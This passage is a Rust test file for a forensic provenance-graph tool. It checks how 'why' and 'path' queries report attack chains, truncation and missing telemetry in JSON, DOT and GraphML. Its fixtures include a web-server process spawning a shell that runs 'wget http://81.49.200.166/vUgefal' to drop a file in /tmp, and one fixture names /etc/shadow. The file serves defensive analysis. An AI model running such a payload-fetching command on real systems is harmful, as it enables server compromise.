mod common;
use aetia_cli::cli::BudgetArgs;
use aetia_cli::{run_closure_query, run_path_query, Format, QueryKind};
use common::snapshot;

fn no_budgets() -> BudgetArgs {
    BudgetArgs {
        max_nodes: None,
        max_edges: None,
        max_depth: None,
    }
}

fn why_doc(name: &str, selector: &str, budgets: BudgetArgs) -> serde_json::Value {
    let (out, _) = run_closure_query(
        &snapshot(name),
        QueryKind::Why,
        selector,
        None,
        None,
        None,
        budgets,
        Format::Json,
        false,
        false,
        false,
    )
    .unwrap();
    serde_json::from_str(&out).expect("valid json")
}

/// The first (for these tests, only) result, with the document's
/// `schema_version` carried alongside so per-result assertions read flat.
fn why_json(name: &str, selector: &str, budgets: BudgetArgs) -> serde_json::Value {
    let doc = why_doc(name, selector, budgets);
    let mut first = doc["results"][0].clone();
    first["schema_version"] = doc["schema_version"].clone();
    first
}

#[test]
fn json_carries_its_own_schema_version_and_the_query_that_produced_it() {
    let v = why_json("wget-drop", "/tmp/vUgefal", no_budgets());
    assert_eq!(v["schema_version"], 7);
    assert_eq!(v["query"]["kind"], "why");
    assert_eq!(v["query"]["selector"], "/tmp/vUgefal");
    assert!(v["query"]["at"].is_string());
    assert_eq!(v["result"]["complete"], true);
    assert_eq!(v["result"]["truncation_reason"], serde_json::Value::Null);
}

#[test]
fn json_edges_carry_their_source_offsets() {
    let v = why_json("wget-drop", "/tmp/vUgefal", no_budgets());
    let edges = v["edges"].as_array().unwrap();
    assert_eq!(edges.len(), 4);
    for e in edges {
        assert!(
            e["source_offsets"][0].is_u64(),
            "every edge is traceable: {e}"
        );
        assert!(e["ts"].is_string());
        assert!(e["kind"].is_string());
    }
}

#[test]
fn json_never_carries_timings() {
    let (out, _) = run_closure_query(
        &snapshot("wget-drop"),
        QueryKind::Why,
        "/tmp/vUgefal",
        None,
        None,
        None,
        no_budgets(),
        Format::Json,
        false,
        false,
        true,
    )
    .unwrap();
    assert!(!out.contains("elapsed"), "{out}");
    assert!(!out.contains("nanos"), "{out}");
}

#[test]
fn json_output_is_byte_stable_across_runs() {
    let a = why_json("multi-root", "/tmp/staged", no_budgets());
    let b = why_json("multi-root", "/tmp/staged", no_budgets());
    assert_eq!(a, b);
    assert_eq!(
        serde_json::to_string(&a).unwrap(),
        serde_json::to_string(&b).unwrap()
    );
}

#[test]
fn json_reports_roots_and_truncated_frontiers_separately() {
    let budgets = BudgetArgs {
        max_nodes: None,
        max_edges: None,
        max_depth: Some(2),
    };
    let v = why_json("wget-drop", "/tmp/vUgefal", budgets);
    assert_eq!(v["result"]["complete"], false);
    assert_eq!(v["result"]["truncation_reason"], "max-depth");
    assert!(!v["truncated_at"].as_array().unwrap().is_empty());
    assert_eq!(v["roots"].as_array().unwrap().len(), 0);
}

#[test]
fn json_keeps_every_parallel_edge() {
    let v = why_json("read-storm", "pid:700", no_budgets());
    assert_eq!(
        v["edges"].as_array().unwrap().len(),
        40_000,
        "collapse is a display concern and must not reach machine output"
    );
}

#[test]
fn dot_output_is_parseable_shaped_and_labels_the_target() {
    let (out, _) = run_closure_query(
        &snapshot("wget-drop"),
        QueryKind::Why,
        "/tmp/vUgefal",
        None,
        None,
        None,
        no_budgets(),
        Format::Dot,
        false,
        false,
        false,
    )
    .unwrap();
    assert!(out.starts_with("digraph aetia {"), "{out}");
    assert!(out.trim_end().ends_with('}'), "{out}");
    assert!(out.contains("->"), "{out}");
    assert!(out.contains("target"), "{out}");
}

#[test]
fn fail_on_truncated_turns_an_incomplete_answer_into_exit_three() {
    let budgets = BudgetArgs {
        max_nodes: None,
        max_edges: None,
        max_depth: Some(1),
    };
    let (_, code) = run_closure_query(
        &snapshot("wget-drop"),
        QueryKind::Why,
        "/tmp/vUgefal",
        None,
        None,
        None,
        budgets,
        Format::Text,
        true,
        false,
        false,
    )
    .unwrap();
    assert_eq!(code.code(), 3);
}

#[test]
fn without_the_flag_a_truncated_answer_still_exits_zero() {
    let budgets = BudgetArgs {
        max_nodes: None,
        max_edges: None,
        max_depth: Some(1),
    };
    let (_, code) = run_closure_query(
        &snapshot("wget-drop"),
        QueryKind::Why,
        "/tmp/vUgefal",
        None,
        None,
        None,
        budgets,
        Format::Text,
        false,
        false,
        false,
    )
    .unwrap();
    assert_eq!(
        code.code(),
        0,
        "truncation is a real answer, honestly labelled"
    );
}

/// `path`'s single result, with the document's `schema_version` carried
/// alongside, exactly as `why_json` does for the closure queries.
fn path_json(fixture: &str, from: &str, to: &str, after: &str) -> serde_json::Value {
    let doc = path_doc(fixture, from, to, after);
    let mut first = doc["results"][0].clone();
    first["schema_version"] = doc["schema_version"].clone();
    first
}

fn path_doc(fixture: &str, from: &str, to: &str, after: &str) -> serde_json::Value {
    let (out, _) = run_path_query(
        &snapshot(fixture),
        from,
        to,
        None,
        after,
        Format::Json,
        false,
        false,
    )
    .unwrap();
    serde_json::from_str(&out).expect("valid json")
}

#[test]
fn path_json_reports_hops_and_both_endpoints() {
    let v = path_json("wget-drop", "pid:4721", "/tmp/vUgefal", "0");
    assert_eq!(v["schema_version"], 7);
    assert_eq!(v["query"]["kind"], "path");
    assert_eq!(v["result"]["hops"], 3);
    assert_eq!(v["nodes"].as_array().unwrap().len(), 4);
}

#[test]
fn an_ambiguous_selector_yields_one_document_with_one_result_per_match() {
    let v = why_doc("recreated-path", "/tmp/vUgefal", no_budgets());
    assert_eq!(v["schema_version"], 7);
    assert_eq!(v["results"].as_array().unwrap().len(), 2);
}

#[test]
fn a_single_match_is_still_a_one_element_results_array() {
    let v = why_doc("wget-drop", "/tmp/vUgefal", no_budgets());
    assert_eq!(v["results"].as_array().unwrap().len(), 1);
}

#[test]
fn dot_labels_an_incomplete_result_at_graph_level() {
    let budgets = BudgetArgs {
        max_nodes: None,
        max_edges: None,
        max_depth: Some(2),
    };
    let (out, _) = run_closure_query(
        &snapshot("wget-drop"),
        QueryKind::Why,
        "/tmp/vUgefal",
        None,
        None,
        None,
        budgets,
        Format::Dot,
        false,
        false,
        false,
    )
    .unwrap();
    assert!(out.contains("INCOMPLETE: truncated (max-depth)"), "{out}");
    assert!(out.contains("truncated frontier"), "{out}");
}

/// Fix 2: `path` must be the same document as every other query. A consumer
/// running `jq '.results[]'` across a pipeline of queries gets nothing back
/// from `path` if it ships a second, incompatible schema.
#[test]
fn path_json_is_one_results_array_like_every_other_query() {
    let doc = path_doc("wget-drop", "pid:4721", "/tmp/vUgefal", "0");
    assert_eq!(doc["schema_version"], 7);
    let results = doc["results"].as_array().expect("a results array");
    assert_eq!(results.len(), 1);
    assert_eq!(results[0]["query"]["kind"], "path");
    assert_eq!(results[0]["result"]["complete"], true);
}

/// Fixes 1 and 2: no route is an answer, and it is an answer in the format
/// that was asked for. It used to emit an English sentence at exit 0, which a
/// consumer could not tell apart from the tool breaking.
#[test]
fn a_route_that_does_not_exist_is_still_a_json_document() {
    let (out, code) = run_path_query(
        &snapshot("wget-drop"),
        "/tmp/vUgefal",
        "pid:4721",
        None,
        "0",
        Format::Json,
        false,
        false,
    )
    .unwrap();
    let doc: serde_json::Value = serde_json::from_str(&out).expect("valid json");
    assert_eq!(doc["schema_version"], 7);
    assert_eq!(
        doc["results"].as_array().unwrap().len(),
        1,
        "a negative is ONE element carrying `route: null`, not an empty array"
    );
    assert!(doc["results"][0]["result"]["route"].is_null());
    assert_eq!(code.code(), 0);
}

/// Fix 1: and in DOT, an empty digraph rather than prose graphviz cannot read.
#[test]
fn a_route_that_does_not_exist_is_still_a_digraph() {
    let (out, code) = run_path_query(
        &snapshot("wget-drop"),
        "/tmp/vUgefal",
        "pid:4721",
        None,
        "0",
        Format::Dot,
        false,
        false,
    )
    .unwrap();
    assert!(out.starts_with("digraph aetia {"), "{out}");
    assert!(out.trim_end().ends_with('}'), "{out}");
    assert!(!out.contains("->"), "no route means no edges: {out}");
    assert!(out.contains("no path"), "and it says so: {out}");
    assert_eq!(code.code(), 0);
}

/// Fixes 2 and 3: the observation anchor the spec requires always be echoed,
/// and the match counts that say the selector was ambiguous.
#[test]
fn path_json_echoes_the_anchor_and_both_match_counts() {
    let v = path_json("recreated-path", "pid:4991", "/tmp/vUgefal", "0");
    assert_eq!(v["query"]["from"], "pid:4991");
    assert_eq!(v["query"]["to"], "/tmp/vUgefal");
    assert_eq!(v["query"]["after"], "1970-01-01T00:00:00.000000000Z");
    assert_eq!(v["query"]["from_matches"], 1);
    assert_eq!(
        v["query"]["to_matches"], 2,
        "the re-created file is two entities"
    );
}

/// The anchor is echoed on the no-route branch too: "nothing after this
/// instant" is only meaningful if the instant is stated.
#[test]
fn a_missing_route_still_echoes_the_anchor_in_dot() {
    let (out, _) = run_path_query(
        &snapshot("recreated-path"),
        "/tmp/vUgefal",
        "pid:4991",
        None,
        "0",
        Format::Dot,
        false,
        false,
    )
    .unwrap();
    assert!(out.contains("1970-01-01T00:00:00.000000000Z"), "{out}");
    assert!(out.contains("2 matches"), "{out}");
}

/// Fix 5: a node id is an index into one document and renumbers on the next
/// build. A consumer that stores the target and compares it across rebuilds
/// needs an identity that survives one.
#[test]
fn json_carries_the_targets_stable_entity_beside_its_document_local_id() {
    let v = why_json("wget-drop", "/tmp/vUgefal", no_budgets());
    let entity = v["query"]["entity"].as_str().expect("a target entity");
    assert_eq!(entity.len(), 32, "a 32-hex-digit entity id: {entity}");

    // It is the entity of the node the id names, not of some other node.
    let target = v["query"]["target"].as_u64().unwrap();
    let node = v["nodes"]
        .as_array()
        .unwrap()
        .iter()
        .find(|n| n["id"].as_u64() == Some(target))
        .expect("the target is in nodes");
    assert_eq!(node["entity"], entity);
}

/// And the document says which of the two is safe to keep.
#[test]
fn json_says_which_identity_survives_a_rebuild() {
    let doc = why_doc("wget-drop", "/tmp/vUgefal", no_budgets());
    let note = doc["identity"].as_str().expect("an identity note");
    assert!(note.contains("nodes[].entity"), "{note}");
}

// ---- path completeness ---------------------------------------------------

/// Write a prebuilt graph beside the shared fixtures. The `path_severed_*`
/// fixtures are not in `aetia_fixtures::all()`, so `snapshot(name)` cannot
/// reach them. Each test passes its own name: tests run concurrently, and
/// rewriting a snapshot truncates a file another test may be mmapping.
fn write_fixture(name: &str, graph: aetia_graph::Graph) -> std::path::PathBuf {
    let dir = std::env::temp_dir().join(format!("aetia-cli-machine-{}", std::process::id()));
    std::fs::create_dir_all(&dir).unwrap();
    let path = dir.join(format!("{name}.aetia"));
    graph.write_snapshot(&path).unwrap();
    path
}

fn path_out(name: &str, g: aetia_graph::Graph, from: &str, to: &str, format: Format) -> String {
    let p = write_fixture(name, g);
    let (out, code) = run_path_query(&p, from, to, None, "0", format, false, false).expect("query");
    assert_eq!(code.code(), 0);
    out
}

/// Join lines with a trailing newline, so each line of an expected output is
/// written out and its order and inner spacing are pinned.
fn lines(ls: &[&str]) -> String {
    let mut s = ls.join("\n");
    s.push('\n');
    s
}

#[test]
fn the_whole_incomplete_negative_dot_is_pinned_byte_for_byte() {
    let out = path_out(
        "dot-negative-incomplete",
        aetia_fixtures::path_severed_frontier(),
        "pid:100",
        "path:/tmp/island",
        Format::Dot,
    );
    assert_eq!(
        out,
        lines(&[
            "digraph aetia {",
            "  rankdir=LR;",
            "  node [shape=box];",
            "  // verified: no (section checksums were NOT checked; pass --verify to check them)",
            "  label=\"no path from pid:100 to path:/tmp/island at or after 1970-01-01T00:00:00.000000000Z   from: 1 match   to: 1 match   complete: false   1 expanded node had outbound edges missing from this graph, so this absence is unproven\";",
            "  labelloc=t;",
            "}",
        ])
    );
}

#[test]
fn the_whole_complete_negative_dot_is_pinned_byte_for_byte() {
    let out = path_out(
        "dot-negative-complete",
        aetia_fixtures::false_dependency(),
        "path:/etc/shadow",
        "path:/tmp/vUgefal",
        Format::Dot,
    );
    assert_eq!(
        out,
        lines(&[
            "digraph aetia {",
            "  rankdir=LR;",
            "  node [shape=box];",
            "  // verified: no (section checksums were NOT checked; pass --verify to check them)",
            "  label=\"no path from path:/etc/shadow to path:/tmp/vUgefal at or after 1970-01-01T00:00:00.000000000Z   from: 1 match   to: 1 match   complete: true   no expanded node had outbound edges missing from this graph, so this absence is proven; a drop that named nothing marks no node and is not counted here\";",
            "  labelloc=t;",
            "}",
        ]),
        "the picture affirms a proven absence too, and never by saying nothing"
    );
}

/// A route is found AND the answer is incomplete. The severed node is on the
/// route, so it is marked the way the closure renderer marks a severed frontier.
#[test]
fn the_whole_incomplete_route_dot_is_pinned_byte_for_byte() {
    let out = path_out(
        "dot-route-incomplete",
        aetia_fixtures::path_severed_shallow(),
        "pid:100",
        "pid:101",
        Format::Dot,
    );
    assert_eq!(
        out,
        lines(&[
            "digraph aetia {",
            "  rankdir=LR;",
            "  node [shape=box];",
            "  // verified: no (section checksums were NOT checked; pass --verify to check them)",
            "  label=\"path   after: 1970-01-01T00:00:00.000000000Z   from: 1 match   to: 1 match   complete: false   1 expanded node had outbound edges missing from this graph, so a shorter route may exist that this graph cannot show\";",
            "  labelloc=t;",
            "  n0 [label=\"Process 100 start\", style=dashed, xlabel=\"severed frontier: an outbound edge of the start process was dropped\"];",
            "  n1 [label=\"File /tmp/mid\"];",
            "  n2 [label=\"Process 101 end\"];",
            "  n0 -> n1 [label=\"Write\"];",
            "  n1 -> n2 [label=\"Read\"];",
            "}",
        ])
    );
}

#[test]
fn the_whole_complete_route_dot_is_pinned_byte_for_byte() {
    let out = path_out(
        "dot-route-complete",
        aetia_fixtures::wget_drop(),
        "pid:4721",
        "path:/tmp/vUgefal",
        Format::Dot,
    );
    assert_eq!(
        out,
        lines(&[
            "digraph aetia {",
            "  rankdir=LR;",
            "  node [shape=box];",
            "  // verified: no (section checksums were NOT checked; pass --verify to check them)",
            "  label=\"path   after: 1970-01-01T00:00:00.000000000Z   from: 1 match   to: 1 match   complete: true   no expanded node had outbound edges missing from this graph, so no shorter route is hidden; a drop that named nothing marks no node and is not counted here\";",
            "  labelloc=t;",
            "  n1 [label=\"Process 4721 nginx: worker process\"];",
            "  n2 [label=\"Process 4988 /bin/sh -c wget http://81.49.200.166/vUgefal\"];",
            "  n3 [label=\"Process 4991 wget http://81.49.200.166/vUgefal\"];",
            "  n4 [label=\"File /tmp/vUgefal\"];",
            "  n1 -> n2 [label=\"Spawn\"];",
            "  n2 -> n3 [label=\"Spawn\"];",
            "  n3 -> n4 [label=\"Write\"];",
            "}",
        ])
    );
}

fn path_document(name: &str, g: aetia_graph::Graph, from: &str, to: &str) -> serde_json::Value {
    let out = path_out(name, g, from, to, Format::Json);
    serde_json::from_str(&out).expect("json")
}

const ANCHOR: &str = "1970-01-01T00:00:00.000000000Z";

#[test]
fn a_path_negative_emits_one_result_element_carrying_completeness() {
    let doc = path_document(
        "json-negative-incomplete",
        aetia_fixtures::path_severed_frontier(),
        "pid:100",
        "path:/tmp/island",
    );
    assert_eq!(
        doc,
        serde_json::json!({
            "schema_version": 7,
            "identity": "node ids are local to this document and renumber on every build; nodes[].entity is the identity that survives one",
            "provenance": {
                "read": { "truncated": false },
                "limit_applied": null,
                "verified": false,
                "deduped": false,
                "inputs": [],
                "drops_naming_nothing": null,
            },
            "results": [{
                "query": {
                    "kind": "path", "from": "pid:100", "to": "path:/tmp/island", "host": null,
                    "after": ANCHOR, "from_matches": 1, "to_matches": 1,
                },
                "result": {
                    "route": null, "complete": false,
                    "hops": null, "start_ts": null, "end_ts": null,
                },
                "nodes": [],
                "edges": [],
                "severed_at": [1],
                "severed": [{
                    "node": 1,
                    "direction": "outbound",
                    "reason": "the onward edges of /tmp/mid were dropped",
                }],
            }],
        }),
        "one element, route null, nodes/edges present and empty, severed_at a sibling of them"
    );
}

#[test]
fn a_complete_path_negative_says_so_in_json() {
    let doc = path_document(
        "json-negative-complete",
        aetia_fixtures::false_dependency(),
        "path:/etc/shadow",
        "path:/tmp/vUgefal",
    );
    assert_eq!(
        doc["results"],
        serde_json::json!([{
            "query": {
                "kind": "path", "from": "path:/etc/shadow", "to": "path:/tmp/vUgefal", "host": null,
                "after": ANCHOR, "from_matches": 1, "to_matches": 1,
            },
            "result": {
                "route": null, "complete": true,
                "hops": null, "start_ts": null, "end_ts": null,
            },
            "nodes": [],
            "edges": [],
            "severed_at": [],
            "severed": [],
        }])
    );
}

/// A route is found and the answer is still incomplete.
#[test]
fn an_incomplete_route_reports_the_route_and_the_severed_nodes_in_json() {
    let doc = path_document(
        "json-route-incomplete",
        aetia_fixtures::path_severed_shallow(),
        "pid:100",
        "pid:101",
    );
    let results = doc["results"].as_array().expect("results");
    assert_eq!(results.len(), 1);
    let r = &results[0];
    assert_eq!(
        r["result"],
        serde_json::json!({
            "route": {"from": 0, "to": 2},
            "complete": false,
            "hops": 2,
            "start_ts": "1970-01-01T00:00:00.000001000Z",
            "end_ts": "1970-01-01T00:00:00.000002000Z",
        })
    );
    let ids: Vec<u64> = r["nodes"]
        .as_array()
        .unwrap()
        .iter()
        .map(|n| n["id"].as_u64().unwrap())
        .collect();
    assert_eq!(ids, vec![0, 1, 2]);
    assert_eq!(r["edges"].as_array().unwrap().len(), 2);
    assert_eq!(
        r["severed_at"],
        serde_json::json!([0]),
        "bare ids, as the closure queries emit them"
    );
    assert_eq!(
        r["severed"],
        serde_json::json!([{
            "node": 0,
            "direction": "outbound",
            "reason": "an outbound edge of the start process was dropped",
        }]),
        "the objects live in the sibling `severed` array"
    );
    assert!(
        r["result"].get("severed_at").is_none() && r["result"].get("severed").is_none(),
        "the severed lists are siblings of nodes, not fields of result"
    );
}

#[test]
fn a_complete_route_reports_complete_and_an_empty_severed_at_in_json() {
    let doc = path_document(
        "json-route-complete",
        aetia_fixtures::wget_drop(),
        "pid:4721",
        "path:/tmp/vUgefal",
    );
    assert_eq!(doc["results"].as_array().unwrap().len(), 1);
    let r = &doc["results"][0];
    assert_eq!(r["result"]["complete"], true);
    assert_eq!(r["result"]["hops"], 3);
    assert_eq!(
        r["result"]["route"],
        serde_json::json!({"from": 1, "to": 4})
    );
    assert_eq!(r["nodes"].as_array().unwrap().len(), 4);
    assert_eq!(r["edges"].as_array().unwrap().len(), 3);
    assert_eq!(r["severed_at"], serde_json::json!([]));
    assert_eq!(r["severed"], serde_json::json!([]));
}

/// Two pairs share severed nodes, discovered in an order that is neither
/// sorted nor duplicate-free. `path:/tmp/s` is two files and neither reaches
/// the target. Pair one expands `high` only; pair two expands `low` then
/// `high`. The raw concatenation is therefore [high, low, high], and the
/// document must hold [low, high]: nothing lost, sorted ascending, `high` once.
#[test]
fn severed_at_is_the_sorted_deduplicated_union_across_pairs() {
    use aetia_graph::GraphBuilder;
    use aetia_model::{
        Attribution, EdgeKind, EntityId, EntityRef, Event, Fidelity, NodeAttrs, NodeKind, Severed,
        Timestamp,
    };
    fn proc_ref(id: u128, pid: u32) -> EntityRef {
        let mut r = EntityRef::new(EntityId(id), NodeKind::Process);
        r.attrs = NodeAttrs {
            pid: Some(pid),
            cmdline: Some(format!("proc{id}")),
            ..NodeAttrs::default()
        };
        r
    }
    fn file_ref(id: u128, path: &str) -> EntityRef {
        let mut r = EntityRef::new(EntityId(id), NodeKind::File);
        r.attrs = NodeAttrs {
            path: Some(path.to_string()),
            ..NodeAttrs::default()
        };
        r
    }
    let mut b = GraphBuilder::new("test", "two-pairs-shared-severance");
    let edges = [
        // `low` (entity 1) is declared first so it takes the lower node id.
        (file_ref(10, "/tmp/low-src"), proc_ref(1, 1)),
        (file_ref(11, "/tmp/high-src"), proc_ref(2, 2)),
        // pair one: the first /tmp/s reaches `high`.
        (file_ref(20, "/tmp/s"), proc_ref(2, 2)),
        // pair two: the second /tmp/s reaches `low`, then `high`.
        (file_ref(21, "/tmp/s"), proc_ref(1, 1)),
        (file_ref(21, "/tmp/s"), proc_ref(2, 2)),
        // the target, reachable from nothing above.
        (file_ref(30, "/tmp/elsewhere"), proc_ref(99, 99)),
    ];
    for (i, (src, dst)) in edges.into_iter().enumerate() {
        b.push(Event {
            ts: Timestamp(1_000 * (i as i64 + 1)),
            kind: EdgeKind::Read,
            src,
            dst,
            source_offset: i as u64 + 1,
        });
    }
    b.note_drop(
        &[
            Attribution {
                entity: EntityId(1),
                severed: Severed::Outbound,
            },
            Attribution {
                entity: EntityId(2),
                severed: Severed::Outbound,
            },
        ],
        "outbound edges missing",
    );
    let p = write_fixture("json-union", b.freeze(Fidelity::unqualified()));
    let (out, _) = run_path_query(
        &p,
        "path:/tmp/s",
        "pid:99",
        None,
        "0",
        Format::Json,
        false,
        false,
    )
    .expect("query");
    let v: serde_json::Value = serde_json::from_str(&out).expect("json");
    let r = &v["results"][0];
    assert_eq!(r["query"]["from_matches"], 2, "two pairs were searched");
    assert_eq!(r["result"]["complete"], false);
    assert!(r["result"]["route"].is_null());

    // `low` and `high` are nodes 1 and 3 (each is declared after its source).
    assert_eq!(
        r["severed_at"],
        serde_json::json!([1, 3]),
        "both severed nodes, each exactly once, ascending"
    );
    let described: Vec<&serde_json::Value> = r["severed"]
        .as_array()
        .unwrap()
        .iter()
        .map(|s| &s["node"])
        .collect();
    assert_eq!(
        described,
        vec![&serde_json::json!(1), &serde_json::json!(3)],
        "the object list agrees with the id list"
    );
}

/// A severed node the search expanded but the route never visits is named in
/// the graph label and is not drawn: dot renders the route, and inventing a
/// node for it would misrepresent the picture.
#[test]
fn a_severed_node_off_the_route_is_in_the_label_and_not_drawn() {
    let out = path_out(
        "dot-off-route",
        aetia_fixtures::path_severed_off_route(),
        "pid:100",
        "pid:101",
        Format::Dot,
    );
    assert_eq!(
        out,
        lines(&[
            "digraph aetia {",
            "  rankdir=LR;",
            "  node [shape=box];",
            "  // verified: no (section checksums were NOT checked; pass --verify to check them)",
            "  label=\"path   after: 1970-01-01T00:00:00.000000000Z   from: 1 match   to: 1 match   complete: false   1 expanded node had outbound edges missing from this graph, so a shorter route may exist that this graph cannot show\";",
            "  labelloc=t;",
            "  n0 [label=\"Process 100 start\"];",
            "  n1 [label=\"File /tmp/step\"];",
            "  n3 [label=\"Process 101 end\"];",
            "  n0 -> n1 [label=\"Write\"];",
            "  n1 -> n3 [label=\"Read\"];",
            "}",
        ]),
        "the severed /tmp/side is counted in the label and has no node line"
    );
    assert!(!out.contains("/tmp/side"), "{out}");
}

/// Each `severed` object carries ITS OWN node's drop reason, not the first
/// severed node's reason repeated down the list.
///
/// Nothing else in the suite could tell those apart: four `path_severed_*`
/// fixtures sever exactly one node, and `path_severed_ordered` and the
/// `json-union` fixture above each sever two through a SINGLE `note_drop`, so
/// both nodes read the same string and any node's reason satisfies every
/// assertion. Appendix A tells an operator to read that reason to tell an
/// expected gap from real damage, so a renderer that attached the wrong node's
/// reason would point the investigation at the wrong telemetry record while the
/// document still looked well-formed.
#[test]
fn each_severed_node_reports_its_own_drop_reason_in_json() {
    let doc = path_document(
        "json-two-reasons",
        aetia_fixtures::path_severed_two_reasons(),
        "pid:100",
        "pid:101",
    );
    let r = &doc["results"][0];
    assert_eq!(r["result"]["complete"], false);
    assert_eq!(r["severed_at"], serde_json::json!([0, 1]));
    assert_eq!(
        r["severed"][0]["reason"],
        serde_json::json!("an exec by the start process was never recorded"),
        "node 0 is `start`"
    );
    assert_eq!(
        r["severed"][1]["reason"],
        serde_json::json!("a write by the mid process named a file no record defines"),
        "node 1 is `mid`, and its reason is its own"
    );
    assert_ne!(
        r["severed"][0]["reason"], r["severed"][1]["reason"],
        "the fixture exists to make these differ"
    );
}

/// `direction` says what the node LOST, derived from its severance flags, not
/// which way the search was walking.
///
/// `path` only ever walks forward, so emitting the constant `"outbound"` looked
/// harmless — but the closure queries derive the key, so a node severed both
/// ways read `both` from `why` and `outbound` from `path` for the same
/// severance, and a consumer reading `.severed[].direction` cannot be made to
/// branch on which query produced the document. `mid` is severed in both
/// directions in this fixture and `start` outbound only, so a constant cannot
/// satisfy both rows.
#[test]
fn severed_direction_is_derived_from_the_node_not_from_the_search() {
    let doc = path_document(
        "json-derived-direction",
        aetia_fixtures::path_severed_two_reasons(),
        "pid:100",
        "pid:101",
    );
    let r = &doc["results"][0];
    assert_eq!(
        r["severed"],
        serde_json::json!([
            {
                "node": 0,
                "direction": "outbound",
                "reason": "an exec by the start process was never recorded",
            },
            {
                "node": 1,
                "direction": "both",
                "reason": "a write by the mid process named a file no record defines",
            },
        ]),
        "`mid` lost edges in both directions and must say so"
    );
}

/// And the two queries agree about the same node, which is the property the
/// derivation exists for: `path` and `why` both report `mid` with
/// `direction: both`, and `path` must not under-report it as `outbound`.
///
/// `why` is anchored at the epoch so that `mid` has no time-valid incoming
/// edge and is therefore a terminal: the closure rule is frontier-only, so a
/// node it merely passed through is not a severed frontier. `path`'s rule is
/// per expanded node, which is the documented difference between the two and
/// not what this test is about — once both lists contain `mid`, its
/// `direction` must agree.
#[test]
fn path_and_why_report_the_same_direction_for_the_same_node() {
    let g = aetia_fixtures::path_severed_two_reasons();
    let mid = g.nodes_by_pid(102)[0];
    let p = write_fixture("json-direction-parity", g);

    let (path_out, _) = run_path_query(
        &p,
        "pid:100",
        "pid:101",
        None,
        "0",
        Format::Json,
        false,
        false,
    )
    .expect("path");
    let path_doc: serde_json::Value = serde_json::from_str(&path_out).expect("json");
    let from_path = path_doc["results"][0]["severed"]
        .as_array()
        .expect("severed")
        .iter()
        .find(|s| s["node"] == serde_json::json!(mid.0))
        .map(|s| s["direction"].clone());

    let (why_out, _) = run_closure_query(
        &p,
        QueryKind::Why,
        "pid:102",
        None,
        None,
        Some("0"),
        no_budgets(),
        Format::Json,
        false,
        false,
        false,
    )
    .expect("why");
    let why_doc: serde_json::Value = serde_json::from_str(&why_out).expect("json");
    let from_why = why_doc["results"][0]["severed"]
        .as_array()
        .expect("severed")
        .iter()
        .find(|s| s["node"] == serde_json::json!(mid.0))
        .map(|s| s["direction"].clone());

    assert_eq!(from_path, Some(serde_json::json!("both")), "{path_out}");
    assert_eq!(from_why, from_path, "one node, one answer: {why_out}");
}

/// The same per-node reason, in the third renderer: dot annotates each severed
/// node ON THE ROUTE with its own reason, and both of these are on the route.
#[test]
fn each_severed_route_node_reports_its_own_drop_reason_in_dot() {
    let out = path_out(
        "dot-two-reasons",
        aetia_fixtures::path_severed_two_reasons(),
        "pid:100",
        "pid:101",
        Format::Dot,
    );
    assert_eq!(
        out,
        lines(&[
            "digraph aetia {",
            "  rankdir=LR;",
            "  node [shape=box];",
            "  // verified: no (section checksums were NOT checked; pass --verify to check them)",
            "  label=\"path   after: 1970-01-01T00:00:00.000000000Z   from: 1 match   to: 1 match   complete: false   2 expanded nodes had outbound edges missing from this graph, so a shorter route may exist that this graph cannot show\";",
            "  labelloc=t;",
            "  n0 [label=\"Process 100 start\", style=dashed, xlabel=\"severed frontier: an exec by the start process was never recorded\"];",
            "  n1 [label=\"Process 102 mid\", style=dashed, xlabel=\"severed frontier: a write by the mid process named a file no record defines\"];",
            "  n2 [label=\"Process 101 end\"];",
            "  n0 -> n1 [label=\"Spawn\"];",
            "  n1 -> n2 [label=\"Spawn\"];",
            "}",
        ]),
        "two reasons, each on the node it belongs to"
    );
}

/// The document says what the snapshot was built from, so a published answer
/// can be read without the shell history that produced it. It sits beside
/// `identity` rather than inside each result because it describes the
/// snapshot, not any one answer, and a selector may match several entities.
#[test]
fn the_document_carries_the_snapshot_provenance() {
    let doc = why_doc("wget-drop", "/tmp/vUgefal", no_budgets());

    assert!(
        doc["provenance"].is_object(),
        "provenance is a document-level block:\n{doc}"
    );
    assert_eq!(doc["provenance"]["read"]["truncated"], false);
    assert!(
        doc["provenance"]["inputs"].is_array(),
        "inputs is always present, even when empty:\n{doc}"
    );
    assert!(
        doc["results"][0]["provenance"].is_null(),
        "provenance is stated once, not repeated per result"
    );
}

/// A fixture snapshot is built through the builder without `set_inputs`, so it
/// has no manifest. The block still appears, with an empty list: "nothing was
/// recorded" is a different statement from "this key is missing", and only the
/// first one is honest.
#[test]
fn a_snapshot_with_no_manifest_still_states_its_provenance() {
    let doc = why_doc("wget-drop", "/tmp/vUgefal", no_budgets());
    assert_eq!(
        doc["provenance"]["inputs"].as_array().map(Vec::len),
        Some(0)
    );
}

#[test]
fn an_edge_lists_every_record_behind_it() {
    let v = why_json("wget-drop", "/tmp/vUgefal", no_budgets());
    assert_eq!(v["schema_version"], 7);

    let edges = v["edges"].as_array().expect("edges");
    assert!(!edges.is_empty());
    for e in edges {
        let offs = e["source_offsets"]
            .as_array()
            .unwrap_or_else(|| panic!("edge has no source_offsets array: {e}"));
        assert!(
            !offs.is_empty(),
            "every edge names at least one record: {e}"
        );
        assert!(offs.iter().all(|o| o.is_u64()), "{e}");
    }
    assert!(
        edges[0]["source_offset"].is_null(),
        "the scalar key is replaced, not kept alongside"
    );
}

/// A selector that names two entities must still give ONE XML document: two
/// `<graphml>` documents concatenated are not well-formed.
#[test]
fn graphml_for_a_multi_match_selector_is_one_document() {
    let (out, _) = run_closure_query(
        &snapshot("recreated-path"),
        QueryKind::Why,
        "/tmp/vUgefal",
        None,
        None,
        None,
        no_budgets(),
        Format::Graphml,
        false,
        false,
        false,
    )
    .unwrap();
    assert!(out.starts_with("<?xml"), "{out}");
    assert_eq!(out.matches("<?xml").count(), 1, "{out}");
    assert_eq!(out.matches("<graphml").count(), 1, "{out}");
    assert_eq!(out.matches("<graph ").count(), 2, "two matches, two graphs");
    assert!(out.contains(r#"<graph id="g1""#));
    assert!(out.trim_end().ends_with("</graphml>"), "{out}");
}

/// The replacement count belongs to the whole document, and the accumulation
/// happens at the dispatch site, so this drives `run_closure_query` over two
/// matches that each carry control characters (1 and 2). The graph is built
/// here rather than added to the shared fixtures, which would reach the
/// goldens, the bench and the eval harness.
#[test]
fn graphml_counts_replacements_across_every_graph_at_the_dispatch_site() {
    use aetia_model::{
        EdgeKind, EntityId, EntityRef, Event, Fidelity, NodeAttrs, NodeKind, Timestamp,
    };
